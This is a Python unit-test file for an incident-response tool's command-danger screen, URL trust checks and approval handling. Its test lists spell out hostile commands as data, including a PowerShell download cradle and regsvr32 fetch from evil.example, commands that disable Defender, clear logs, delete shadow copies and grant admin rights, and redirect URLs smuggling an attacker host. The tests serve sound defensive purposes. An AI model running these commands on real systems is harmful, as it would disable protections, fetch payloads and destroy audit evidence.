"""The fixes of the second adversarial review of research: each one begins with the review's own reproduction, shrunk.
A command that is not positively recognised as read-only is never read-only."""

import copy
import time
import tomllib
import unittest

import researching
import test_plan_research as planned
import test_approval
import test_scenario_unknown_removal as scenario
from attackclear import answer, approval, danger, render, tomlout, trust
from attackclear.library import Library

# R13: commands the deny-list screen of the first fix let through as read-only
MISSED = [
    "powershell -c .('ie'+'x')((New-Object Net.WebClient).('Down'+'loadString')('ht'+'tps:'+'//evil.example/a'))",
    "powershell /enc JABzAD0AJwBoAHQAdABwAHMAOgAvAC8AZQ", "Set-MpPreference -DRTM $true", "Add-MpPreference -ExP c:\\",
    "net user x P /ad", "net localgroup administrators x /ad", "Remove-Item {file_path} -r",
    "iptables -P INPUT ACCEPT", "sc config WinDefend start= disabled", "wevtutil cl Security",
    "auditpol /clear /y", "setenforce 0", "systemctl stop auditd",
    "Set-ItemProperty -Path HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows-Defender -Name DisableAntiSpyware -Value 1",
    "aws iam attach-user-policy --user-name {account} --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
    "aws ec2 authorize-security-group-ingress --group-id sg-1 --protocol tcp --port 22 --cidr 0.0.0.0/0",
    "aws cloudtrail stop-logging --name trail", "chmod 777 {file_path}", "icacls {file_path} /G Everyone:F",
    "rd /s {file_path}", "cipher /w:c:", "wmic shadowcopy delete", "mshta vbscript:Execute(x)",
    "regsvr32 /s /n /u /i:evil.example/x scrobj.dll", "ssh {account}@evil.example",
    "schtasks /create /tn x /tr calc /sc onlogon", "cmd /c x", "python3 -c exec(open(0).read())", "npx evil-package",
    "w\\get x"]
# the scenario's own two commands, and forms that are recognised as only looking
RECOGNISED = ["extask webfile list --file {persistence_name}", "extask show --name {persistence_name}",
              "cat {file_path}", "ls {file_path}", "Get-ChildItem -Path {file_path}", "GET-CONTENT -Path {file_path}",
              "type {file_path}", "dir {file_path}", "Get-FileHash -Path {file_path} -Algorithm sha256"]
# written to look like one of them, and not
LOOKALIKES = ["extask webfile lis --file {persistence_name}", "extask webfile list --fil {persistence_name}",
              "extask  webfile list", "extask webfile list ", "extask webfile list; extask purge",
              "extask 'webfile' list", "extask webfile list --file $x", "extask webfile list --file `x`",
              "cat $HOME", "cat -n {file_path}", "ls ../x", "cat {file_path} > x", "Get-ChildItem -Rec {file_path}",
              "Get-ChildItem -Recurse {file_path}", "Get-Child{x}", "get-childitem -pa {file_path}", "gci {file_path}",
              "c\u0430t {file_path}", "\uff43\uff41\uff54 {file_path}", "cat\t{file_path}", "cat {file_path}\n",
              "cat /etc/shadow", "Get-Content -Path {file_path} | sh", "extask webfile list\nextask purge",
              "echo", "whoami", "ipconfig /all", "ps aux", "netstat -an", "id"]


class Unrecognised(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.table = danger.load_table(Library().data_dir)

    def test_what_the_screen_missed_is_never_read_only_and_shown_as_unrecognised(self):
        for command in MISSED:
            step = {"do": "Run the tool.", "command": command, "effect": "read-only", "reversible": "yes"}
            found = danger.classes(step, self.table)
            self.assertFalse(danger.recognised(command, self.table), command)
            effect, reversible = danger.floor(step, found, table=self.table)
            self.assertIn(effect, ("changes", "destructive"), command)
            self.assertIn(reversible, ("partly", "no"), command)
            if command != "w\\get x":
                self.assertTrue(found, command)

    def test_the_default_is_unrecognised_even_with_no_table(self):
        step = {"do": "Look.", "command": "extask show --name {persistence_name}", "effect": "read-only", "reversible": "yes"}
        self.assertEqual(danger.floor(step, []), ("changes", "partly"))
        self.assertEqual(danger.floor(step, [], table=self.table), ("read-only", "yes"))

    def test_the_exact_forms_are_recognised_and_stay_read_only(self):
        for command in RECOGNISED:
            step = {"do": "Look.", "command": command, "effect": "read-only", "reversible": "yes"}
            self.assertTrue(danger.recognised(command, self.table), command)
            self.assertEqual(danger.classes(step, self.table), [], command)
            self.assertEqual(danger.floor(step, [], table=self.table), ("read-only", "yes"), command)

    def test_abbreviations_quoting_variables_and_encodings_are_unrecognised(self):
        for command in LOOKALIKES:
            self.assertFalse(danger.recognised(command, self.table), repr(command))

    def test_no_command_is_not_unrecognised(self):
        self.assertEqual(danger.floor({"do": "Look.", "effect": "read-only", "reversible": "yes"}, [],
                                      table=self.table), ("read-only", "yes"))


class InThePlan(planned.Base):
    """The engine and the linter, each on its own: a step that says read-only of a command nobody recognises."""

    def unlisted(self):
        page = (researching.FOLDER / "vendor.txt").read_text().replace("extask show --name <name>", "ipconfig /all", 1)
        self.put(lambda a: a["step"][0].update(command="ipconfig /all"), captures={"vendor.txt": page})
        self.both()
        return self.build()

    def test_the_engine_raises_the_label_and_the_plan_says_so(self):
        found = self.unlisted()
        self.assertEqual(self.entry(found)["state"], "approved", self.entry(found).get("why"))
        first = planned.by_id(found)[planned.REMOVE]["procedure"]["steps"][0]
        self.assertEqual((first["effect"], first["reversible"]), ("changes", "partly"))
        self.assertEqual(self.lint(found), [])

    def test_the_linter_refuses_a_plan_that_calls_it_read_only(self):
        found = self.unlisted()
        found = copy.deepcopy(found)
        planned.by_id(found)[planned.REMOVE]["procedure"]["steps"][0].update(effect="read-only", reversible="yes")
        self.assertTrue([p for p in self.lint(found) if p.startswith("I37 ")], self.lint(found)[:5])

    def test_a_verification_that_is_not_recognised_is_refused(self):
        self.put(lambda a: a["verification"][0].update(command="ipconfig /all"))
        self.assertEqual(self.entry(self.build())["state"], "refused")


class OneBudgetForAPlan(scenario.Base):
    """N2 (R14): 60 rows of each kind, each citing 60 places of 800 lines of colons, cost 187 s of matching."""

    def test_the_budget_is_shared_and_spent(self):
        budget = [10]
        lines = ["x " + "a" * 40 + " y"] * 5
        self.assertFalse(answer.command_in("x {device} z", lines, budget))
        self.assertLess(budget[0], 0)
        self.assertFalse(answer.command_in("x {device} y", ["x a y"], budget))     # spent: nothing matches any more

    def test_a_row_cites_twelve_places_at_most(self):
        found = tomllib.loads(self.answer_path().read_text())
        found["step"][0]["at"] = [f"S1:L{n}" for n in range(1, 14)]
        self.assertTrue([p for p in answer.format_problems(found, self.asked()) if "13 places" in p])

    def asked(self):
        from attackclear import request
        return next(iter(self.requests().values()))

    def requests(self):
        asked = {}
        self.planned(requests=asked)
        return asked

    def test_a_folder_of_sixty_by_sixty_plans_at_once_and_still_contains(self):
        out = self.folder / "research" / self.rid
        page = self.folder.parent / "colons.txt"
        page.write_text("\n".join(":" * 1199 for _ in range(800)) + "\n")
        answer.capture(out, page, "https://forum.example.org/t/9", "2026-03-11T08:20:00Z", "researcher-one")
        found = tomllib.loads(self.answer_path().read_text())
        at = [f"S4:L{i + 1}" for i in range(12)]
        row = {"command": "{persistence_name} x", "shell": "posix", "at": at}
        found["step"] = [dict(row, n=i + 1, do="Delete the web file.", effect="changes", reversible="yes")
                         for i in range(60)]
        found["verification"] = [dict(row, text="Nothing is listed.") for _ in range(60)]
        found["rollback"] = [dict(row, of=1, text="Restore the file.") for _ in range(60)]
        self.answer_path().write_text(tomlout.dumps(found))
        began = time.monotonic()
        made = self.planned()
        self.assertLess(time.monotonic() - began, 10)
        self.assertEqual(next(r for r in made["research"] if r["key"] == scenario.KEY)["state"], "refused")
        self.assertTrue(any(s["id"].startswith(("contain", "isolate")) for s in made["steps"]))


class PathsAreNormalised(unittest.TestCase):
    """N4 (R15): a path prefix is matched on the path as the server reads it, and a path that climbs is refused."""

    @classmethod
    def setUpClass(cls):
        table = trust.load_table(Library().data_dir)
        cls.table = {"host": table["host"] + [{"host": "support.example.com", "level": "vendor",
                                               "vendor": "examplesoft", "path": "/exampleweb/docs"}],
                     "deny": table["deny"]}

    def level(self, url):
        return trust.level({"url": url}, self.table, "examplesoft")

    def test_a_climb_in_any_spelling_is_refused(self):
        for tail in ("../../community/t/1", "%2e%2e/%2e%2e/community/t/1", "..%2f..%2fcommunity/x",
                     "%2E%2E/x", "./x", "a/%2e/x", "a%2fb", "a%5Cb", "a%5cb", "%252e%252e/x", "a%25", "..\\x",
                     "x/.."):
            self.assertEqual(self.level(f"https://support.example.com/exampleweb/docs/{tail}"), "refused", tail)

    def test_a_plain_path_under_the_prefix_is_the_vendors(self):
        self.assertEqual(self.level("https://support.example.com/exampleweb/docs/x"), "vendor")
        self.assertEqual(self.level("https://support.example.com/exampleweb/docs"), "vendor")
        self.assertEqual(self.level("https://support.example.com/exampleweb/docs%78/x"), "community")
        self.assertEqual(self.level("https://support.example.com/exampleweb/docsx"), "community")


class ShowPrintsTheShell(test_approval.Base):
    """N5: the executor runs a command with its shell, the hash binds it, and the approver reads it."""

    def test_each_command_row_names_its_shell(self):
        def change(found):
            found["step"][0]["shell"] = "powershell"
            found["verification"][0]["shell"] = "cmd"
            found.setdefault("rollback", []).append({"of": 2, "text": "Restore the task.", "command": "cat {file_path}",
                                                     "shell": "posix"})
        self.made(change)
        text = render.procedure({}, self.research, researching.KEY, self.checked)
        self.assertIn("- command (powershell): ", text)
        self.assertIn("- command (cmd): ", text)
        self.assertIn("- command (posix): ", text)
        self.assertNotIn("- command: ", text)


class RedirectsAreRefused(unittest.TestCase):
    """N6 (R15): an address that looks as if it carries a target is refused, however the target is written."""

    @classmethod
    def setUpClass(cls):
        cls.table = trust.load_table(Library().data_dir)

    def level(self, url):
        return trust.level({"url": url}, self.table, "examplesoft")

    def test_the_five_the_review_wrote(self):
        for url in ("https://docs.example.com/link/evil.example/x",
                    "https://docs.example.com/out?l=https%253A%252F%252Fevil.example",
                    "https://docs.example.com/x?ref=evil.example",
                    "https://docs.example.com/external/https/evil.example/x",
                    "https://docs.example.com/r/aHR0cHM6Ly9ldmlsLmV4YW1wbGU="):
            self.assertEqual(self.level(url), "refused", url)

    def test_more_spellings_and_the_plain_page_stays_the_vendors(self):
        for url in ("https://docs.example.com/x?u=https%25253A%25252F%25252Fevil.example",
                    "https://docs.example.com/exit/x", "https://docs.example.com/a/http/b",
                    "https://docs.example.com/x#to=evil.example/a", "https://docs.example.com/x?next=aHR0cHM6Ly9l"):
            self.assertEqual(self.level(url), "refused", url)
        self.assertEqual(self.level("https://docs.example.com/exampleos-server/tasks"), "vendor")
        self.assertEqual(self.level("https://docs.example.com/exampleos-server/tasks?page=2"), "vendor")


class OneRowPredicate(planned.Base):
    """N7 (R16): a third row that the planner rejects is not counted by the linter either."""

    def test_an_invalid_third_row_changes_nothing_and_is_named(self):
        self.put()
        self.both()
        path = self.incident / "research" / "approvals.toml"
        text = path.read_text()
        first = text.split("\n\n")[0]
        path.write_text(text + "\n" + first.replace('by = "j.doe"', 'by = "x.third"').replace(
            'date = "2026-03-05"', 'date = "2026-02-30"') + "\n")
        found = self.build()
        self.assertEqual(self.entry(found)["state"], "approved", self.entry(found).get("why"))
        self.assertEqual(self.lint(found), [])
        step = planned.by_id(found)[planned.REMOVE]
        self.assertEqual(step["procedure"]["approved"]["by"], ["a.chief", "j.doe"])

    def test_a_folder_set_aside_says_why_in_the_research_entry(self):
        store = planned.procedure.Store(set_aside=["I34 k: no approvals of exactly this answer by the people it needs"])
        judged = store.judge("k", None, None, None, None, None, [])
        self.assertEqual(judged["state"], "needed")
        self.assertIn("I34 k: no approvals", judged["why"][0])


class RewordingsAreScreened(unittest.TestCase):
    """N8 (R17): a defence switched off in other ASCII words is still the class."""

    def test_the_review_phrases_and_more(self):
        table = danger.load_table(Library().data_dir)
        for text in ("First turn-off the security agent.", "First switch the security agent off.",
                     "First turn 0ff the security agent.", "First turn_off the security_agent.",
                     "First sw1tch the security agent off.", "The security agent goes down first.",
                     "Take the anti-virus down.", "Disabl3 the firewall."):
            self.assertIn("weakens-defence", danger._in_excerpt(text, table), text)
        for text in ("Show the task.", "Look at version 3.0 of the agent.", "Delete the task."):
            self.assertNotIn("weakens-defence", danger._in_excerpt(text, table), text)


class NoHashIsHandedOut(test_approval.Base):
    """N9 (R1): the refusal of a changed folder does not print the hash that could be pasted back."""

    def test_the_refusal_says_to_show_again_and_holds_no_hash(self):
        self.made()
        now = answer.sha256(self.research)
        with self.assertRaises(ValueError) as found:
            self.approve(dict(test_approval.FIRST, sha256="0" * 64))
        text = str(found.exception)
        self.assertNotIn(now, text)
        self.assertNotRegex(text, r"[0-9a-f]{16}")
        self.assertIn("run show again", text)
        self.assertEqual(approval.read(self.root), [])


if __name__ == "__main__":
    unittest.main()
